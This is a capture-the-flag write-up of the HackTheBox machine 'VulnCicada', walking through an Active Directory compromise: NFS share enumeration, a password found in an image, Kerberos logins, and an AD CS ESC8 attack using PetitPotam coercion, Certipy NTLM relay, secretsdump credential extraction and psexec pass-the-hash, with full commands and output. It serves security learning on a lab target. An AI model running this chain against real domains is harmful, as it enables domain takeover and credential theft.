---
title: "VulnCicada"
platform : "HackTheBox"
difficulty: "Medium"
date: 2026-09-28
thumbnail: "/images/writeups/VulnCicada.png"
description: "A practical Active Directory penetration testing walkthrough covering enumeration, Kerberos authentication, credential access, and privilege escalation."
category: "Active Directory"
tags:
  - Active Directory
  - Kerberos
  - SMB
  - NFS
  - Windows
  - BloodHound
  - ADCS
featured: true
draft: false
---
## 1. Initial Enumeration

---

Let's start with an Nmap scan to learn more about the target infrastructure.

```bash
nmap -sC -sV -A -T4 10.129.234.48
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-26 11:12 -0400
Nmap scan report for 10.129.234.48
Host is up (0.062s latency).
Not shown: 985 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-09-26 15:13:00Z)
111/tcp  open  rpcbind       2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-09-26T15:03:03
|_Not valid after:  2027-09-26T15:03:03
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-09-26T15:03:03
|_Not valid after:  2027-09-26T15:03:03
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nlockmgr      1-4 (RPC #100021)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-09-26T15:03:03
|_Not valid after:  2027-09-26T15:03:03
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2026-09-26T15:03:03
|_Not valid after:  2027-09-26T15:03:03
|_ssl-date: TLS randomness does not represent time
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-09-26T15:14:27+00:00; -7s from scanner time.
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Not valid before: 2026-09-25T15:10:39
|_Not valid after:  2027-03-27T15:10:39
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|10|11|2012|2016 (89%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (89%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (85%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-09-26T15:13:52
|_  start_date: N/A
|_clock-skew: mean: -7s, deviation: 0s, median: -7s

TRACEROUTE (using port 3389/tcp)
HOP RTT      ADDRESS
1   66.42 ms 10.10.14.1
2   67.36 ms 10.129.234.48

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 134.13 seconds

```

Some interesting finds are :

- **Hostname:** `DC-JPQ225`
- **Domain:** `cicada.vl`
- **FQDN:** `DC-JPQ225.cicada.vl`
- **OS:** `Microsoft Windows Server 2022` (Nmap guess)

And some open port maybe we can start with those to enumeration

```bash
80 -> HTTP 
88 -> Kerberos 
111 -> RPCbind 
389 -> LDAP 
445 -> SMB 
464 -> Kerberos password change 
2049 -> NFS 
3268 -> Global Catalog 
3269 -> Global Catalog over SSL 
3389 -> RDP
```

Let's prioritize the services that may expose files or useful information:

- **445/SMB**
- **111/rpcbind → NFS**
- **2049/NFS**

I decided to start with NFS before moving deeper into the Active Directory services and the web service.

## 2. NFS Enumeration

---

#### Step 1 — Enumerating NFS exports

We can use `showmount` to check whether the server exposes any NFS exports.

```bash
showmount -e 10.129.234.48

Export list for 10.129.234.48:
/profiles (everyone)
```

We found `/profiles`, which is accessible to everyone.

#### Step 2 — Creating a mount point

To access the contents of the NFS share locally, I created a mount point under `/mnt`.

`/mnt` is commonly used on Linux systems as a location for mounting filesystems and external storage.

```bash
sudo mkdir -p /mnt/profiles 
```

#### Step 3 — Mounting the NFS share

Now we can mount the remote NFS share to the directory we created.

```bash
sudo mount  -t nfs  10.129.234.48:/profiles /mnt/profiles
```

#### Step 4 — Inspecting the contents

Let's see what is inside the mounted share.

```bash
                                                                                                                     
┌──(kali㉿kali)-[/mnt/profiles]
└─$ tree              
.
├── Administrator
│   ├── Documents  [error opening dir]
│   └── vacation.png
├── Daniel.Marshall
├── Debra.Wright
├── Jane.Carter
├── Jordan.Francis
├── Joyce.Andrews
├── Katie.Ward
├── Megan.Simpson
├── Richard.Gibbons
├── Rosie.Powell
│   ├── Documents  [error opening dir]
│   └── marketing.png
└── Shirley.West

14 directories, 2 files
```

Most of the directories are empty, but two of them contain interesting files:

```bash
Administrator/
├── Documents  [error opening dir]
└── vacation.png

Rosie.Powell/
├── Documents  [error opening dir]
└── marketing.png
```

### 1. /Rosie.Powell

- A `Documents` directory that we cannot access.
- `marketing.png`, which initially cannot be read by our current user.

![Rosie Folder](./vulnlabimg/1.RosieFolder.png)

**We use the `file` command to check the format type, and we see a message.**

**`marketing.png: executable, regular file, no read permission`  ?**

![Rosie Folder](./vulnlabimg/2.RosiePrivilege.png)

Trying to open the file normally also failed, w**e can read a message :`Some files could not be opened: see the test logs for details` .**

![Rosie Folder](./vulnlabimg/3.RosieImage.png)

**Let's consider other options we can try to open this file.**

![Rosie Folder](./vulnlabimg/4.Thinking.gif)

One thing I had not tested yet was opening the file with elevated local privileges.

```bash
┌──(root㉿kali)-[/mnt/profiles/Rosie.Powell]
└─# sudo xdg-open marketing.png
```

This time, it worked.

![Rosie Folder](./vulnlabimg/5.marketing.png)

The image contained an interesting string: **`cicada123`**

At this point, it was worth testing whether this could be a credential.

**Let's take a look at the other directory as well; there might be something useful there. !!!**

### 2. /Administrator

- A `Documents` directory that we cannot access.
- `vacation.png`, which we can read.

![Rosie Folder](./vulnlabimg/6.AdmPriv.png)

I checked the image metadata and points to a link to a website but the information did not reveal anything useful.

![Rosie Folder](./vulnlabimg/7.MetaData.png)

---

## 3. Credential Enmumeration

Let's test the discovered value against SMB and Failed ???

```bash
┌──(root㉿kali)-[/mnt/profiles/Rosie.Powell]
└─# nxc smb 10.129.234.48 -u 'rosie.powell' -p 'Cicada123'

SMB         10.129.234.48   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)                                                                                                   
SMB         10.129.234.48   445    DC-JPQ225        [-] cicada.vl\rosie.powell:cicada123 STATUS_NOT_SUPPORTED 
```

**Looking at it a bit more closely, I understand why it failed:**

- NTLM: False
- Status_Not_Supported

This indicates that NTLM authentication is disabled on the target.

**Once NTLM is disabled, we need to test Kerberos authentication within the domain.**

### 1. Kerberos Authentication

**We used the `-k` option for Kerberos, and it worked.**

```bash
netexec smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k

SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)                                                                                               
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 

```

![Rosie Folder](./vulnlabimg/9.yes.gif)

We now have valid access as `Rosie.Powell` using Kerberos.

**Key takeaway :**  When NTLM is disabled, valid credentials may still be useful through Kerberos. In an Active Directory environment, understanding which authentication protocols are available is important before deciding that a credential is unusable.

---

## 4. **Post-Exploitation** — SMB Share Enumeration

Now that we have access as `Rosie.Powell`, let's enumerate the available SMB shares.

```bash
                                                                                                                      
┌──(root㉿kali)-[/mnt/profiles/Rosie.Powell]
└─# netexec smb DC-JPQ225.Cicada.vl -u Rosie.Powell -p Cicada123 -k --shares

SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)                                                                                                   
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*] Enumerated shares
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        Share           Permissions     Remark
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        -----           -----------     ------
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        ADMIN$                          Remote Admin
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        C$                              Default share
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        CertEnroll      READ            Active Directory Certificate Services share                                                                                                             
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        IPC$            READ            Remote IPC
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        NETLOGON        READ            Logon server share 
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        profiles$       READ,WRITE      
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        SYSVOL          READ            Logon server share 
```

Two shares immediately stand out:

- `profiles$` — the SMB equivalent of the NFS data we previously accessed.
- `CertEnroll` — a share associated with **Active Directory Certificate Services (AD CS)**.

This suggests that AD CS may be worth enumerating next.

## 5. ADCS Enumeration

---

Because NTLM is disabled, we continue using Kerberos authentication with `-k`.

```bash
certipy-ad find -u 'Rosie.Powell@cicada.vl' -p 'Cicada123' \ 
-target DC-JPQ225.cicada.vl -text -stdout -vulnerable -k

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: DC-JPQ225.cicada.vl.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'cicada-DC-JPQ225-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'cicada-DC-JPQ225-CA'
[*] Checking web enrollment for CA 'cicada-DC-JPQ225-CA' @ 'DC-JPQ225.cicada.vl'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Certificate Subject                 : CN=cicada-DC-JPQ225-CA, DC=cicada, DC=vl
    Certificate Serial Number           : 4F64A084A2C354924DD9092B8EEBAD69
    Certificate Validity Start          : 2026-09-26 15:06:41+00:00
    Certificate Validity End            : 2526-09-26 15:16:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : CICADA.VL\Administrators
      Access Rights
        ManageCa                        : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        ManageCertificates              : CICADA.VL\Administrators
                                          CICADA.VL\Domain Admins
                                          CICADA.VL\Enterprise Admins
        Enroll                          : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates

```

The main finding is: `ESC8: Web Enrollment is enabled over HTTP`

### 1. Understanding ESC8

Let's do a little research on this vulnerability to learn a bit more about it.

![Rosie Folder](./vulnlabimg/10.ESC8Search.png)

### **2. How ESC8 works, in short:**

The idea behind this attack is to combine forced authentication with NTLM relay.

The target DC is coerced into authenticating to our listener. We then relay that NTLM authentication to the AD CS Web Enrollment endpoint.

If the relay succeeds, AD CS can issue a certificate representing the machine account.

That certificate can then be used for Kerberos authentication as the domain controller, which can lead to credential extraction from Active Directory.

## 6. ESC8 - NTLM Relay

---

Pasi kerkojm ne internet per kete dobesi zbulojm disa menyra dhe provojm nje ng ato.

## Step 1 — Create a DNS record

- First, we create a DNS record that will point the listener name to our attacking machine.

```bash
bloodyAD -u 'Rosie.Powell' -p 'Cicada123' -d cicada.vl -k 
--host DC-JPQ225.cicada.vl 
add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.10.14.143   

[+] Adding "DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" to "DC=cicada.vl,CN=MicrosoftDNS,DC=DomainDnsZones,DC=cicada,DC=vl"
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

The DNS record:

```bash
DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA
```

points to our attacking machine:

## Step 2 — Start the Certipy relay

- Next, we start an NTLM relay listener with **`Certipy`**.

```bash
certipy relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
```

At this point, Certipy:

1. Starts an SMB listener on port `445`.
2. Waits for a host to authenticate.
3. Relays the received NTLM authentication.
4. Sends the authentication to AD CS Web Enrollment.
5. Requests a certificate using the `DomainController` template.

The AD CS endpoint being targeted is: **`/certsrv/certfnsh.asp`**

## Step 3 — Coerce authentication

- Now we need the domain controller to authenticate to our listener.
- For this, I used NetExec's `coerce_plus` module with PetitPotam.

```bash
nxc smb DC-JPQ225.cicada.vl \
-u 'Rosie.Powell' \
-p 'Cicada123' \
-k \
-M coerce_plus \
-o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam

SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)                                                                                               
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123 
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        VULNERABLE, PetitPotam
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

The resulting attack flow is:

```bash
PetitPotam
    │
    │ forces authentication
    ▼
DC-JPQ225$
    │
    │ NTLM authentication
    ▼
10.10.14.143:445
    │
    │ NTLM relay
    ▼
AD CS Web Enrollment
    │
    │ DomainController template
    ▼
DC certificate
```

## Step 4 — Obtain the certificate

- Now that the DC has been coerced into authenticating to our listener, Certipy can relay that authentication to AD CS.

```bash
certipy relay \
-target 'http://dc-jpq225.cicada.vl/' \
-template DomainController \
-debug
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] (SMB): Received connection from 10.129.234.48, attacking target http://dc-jpq225.cicada.vl
[+] Using target: http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp...
[+] Base URL: http://dc-jpq225.cicada.vl
[+] Path: /certsrv/certfnsh.asp
[+] Using timeout: 10
[+] Using path: /certsrv/certfnsh.asp
[+] Using path: /certsrv/certfnsh.asp
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[+] HTTP server returned status code 200, treating as successful login
[*] (SMB): Authenticating connection from /@10.129.234.48 against http://dc-jpq225.cicada.vl SUCCEED [1]
[+] Generating RSA key
[*] Requesting certificate for '\\' based on the template 'DomainController'
[*] (SMB): Received connection from 10.129.234.48, attacking target http://dc-jpq225.cicada.vl
[+] Using target: http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp...
[+] Base URL: http://dc-jpq225.cicada.vl
[+] Path: /certsrv/certfnsh.asp
[+] Using timeout: 10
[+] Using path: /certsrv/certfnsh.asp
[+] Using path: /certsrv/certfnsh.asp
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] http:///@dc-jpq225.cicada.vl [1] -> HTTP Request: POST http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 89
[*] Retrieving certificate for request ID: 89
[*] http:///@dc-jpq225.cicada.vl [1] -> HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certnew.cer?ReqID=89 "HTTP/1.1 200 OK"
[*] Got certificate with DNS Host Name 'DC-JPQ225.cicada.vl'
[+] Found SID in security extension: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Certificate object SID is 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Saving certificate and private key to 'dc-jpq225.pfx'
[+] Attempting to write data to 'dc-jpq225.pfx'
[+] Data written to 'dc-jpq225.pfx'
[*] Wrote certificate and private key to 'dc-jpq225.pfx'
[*] Exiting...
```

**When the DC authenticates, we see:**

```bash
[*] (SMB): Received connection from 10.129.234.48
```

**Then, we see that the authentication obtained from the DC has been accepted by the AD CS endpoint.**

```bash
[*] (SMB): Authenticating connection from /@10.129.234.48
    against http://dc-jpq225.cicada.vl
    SUCCEED [1]
```

Then, Certipy generates a key pair.

```bash
[+] Generating RSA key
```

**And it requests a certificate for `the DomainController` template.**

**Finally, a `.pfx` file is created containing `the certificate` and `the private key`.**

```bash
dc-jpq225.pfx
```

## Step 5 — Authenticate with the certificate

Now we can use the certificate for Kerberos authentication.

```bash
certipy auth -pfx dc-jpq225.pfx -dc-ip 10.129.234.48

Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

**Certipy authenticates as the DC, obtains a TGT, and saves the credentials to dc-jpq225.ccache.**

**These credentials are stored in the cache; Kerberos programs can now use the obtained ticket.**

```bash
export KRB5CCNAME=dc-jpq225.ccache
```

## 7. Credential Extraction

---

With the domain controller identity available, we can use `secretsdump` to request domain credentials from Active Directory through the DRSUAPI method.

```bash
secretsdump.py \
-k \
-no-pass \
'cicada.vl/dc-jpq225$@DC-JPQ225.cicada.vl' \
-just-dc-user administrator
Impacket v0.14.0.dev0+20260619.174856.9a5621d4 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
Administrator:aes128-cts-hmac-sha1-96:926e5da4d5cd0be6e1cea21769bb35a4
Administrator:des-cbc-md5:fd2a29621f3e7604
[*] Cleaning up... 
```

---

## 8. Lateral Movement / Pass-The-Hash

Now that we have the Administrator NT hash, we can use it for authentication.

I used Impacket's `psexec`:

```bash
impacket-psexec cicada.vl/administrator@DC-JPQ225.cicada.vl -k -hashes :85a0da53871a9d56b6cd05deda3a5e87
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on DC-JPQ225.cicada.vl.....
[*] Found writable share ADMIN$
[*] Uploading file emYdnPzr.exe
[*] Opening SVCManager on DC-JPQ225.cicada.vl.....
[*] Creating service HERx on DC-JPQ225.cicada.vl.....
[*] Starting service HERx.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.20348.2700]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32> 
```

### Why use PsExec?

PsExec provides remote command execution through SMB and the Windows Service Control Manager.

The basic process is:

1. Connect to the target through SMB.
2. Access the `ADMIN$` share.
3. Upload an executable.
4. Communicate with the Service Control Manager.
5. Create a Windows service.
6. Start the service.
7. Receive a shell using the privileges of the authenticated account.

In this case, the authenticated account is `Administrator`.

---

## 10. Flags

At this point, we have administrative access to the machine.

```bash
C:\Users\Administrator\Desktop> type user.txt
7566acc7f6*********************

C:\Users\Administrator\Desktop> type root.txt
436c26ab***********************
```

---

### Summary

This box chains together three separate weaknesses into a full domain compromise:

1. **Misconfigured NFS export** exposing user profile folders to anonymous access
2. **A leaked credential hidden inside an image file** with restrictive permissions bypassed via root
3. **ESC8 (AD CS Web Enrollment over HTTP)** exploited through NTLM coercion + relay to impersonate the Domain Controller and ultimately DCSync the Administrator's hash
